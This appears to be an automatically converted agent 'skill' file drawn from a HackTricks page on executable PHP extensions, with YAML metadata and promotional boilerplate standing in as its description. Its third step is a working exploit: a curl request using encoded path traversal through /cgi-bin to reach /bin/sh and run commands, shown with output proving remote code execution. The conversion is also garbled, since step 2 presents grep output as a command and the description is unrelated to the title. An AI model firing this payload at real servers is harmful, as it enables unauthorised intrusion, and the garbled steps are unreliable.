---
id: challenge-executable-php-extensions-0f082d
name: Executable PHP extensions
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.
category: misc
triggers: [executable php extensions, general, unknown, executable, php, extensions]
tools: [curl]
artifacts: [.conf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-432b5ee3dce8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Executable PHP extensions

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-432b5ee3dce8.json` (`TECH-FA243079625FEFE1`)
**Source validation:** `imported`

## When to use

- Executable PHP extensions
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
grep -R -B1 "httpd-php" /etc/apache2
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
/etc/apache2/mods-available/php5.conf
/etc/apache2/mods-enabled/php5.conf
/etc/apache2/mods-available/php7.3.conf
/etc/apache2/mods-enabled/php7.3.conf
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl http://{target_ip}/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh --data 'echo Content-Type: text/plain; echo; id; uname'
uid=1(daemon) gid=1(daemon) groups=1(daemon)
Linux
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
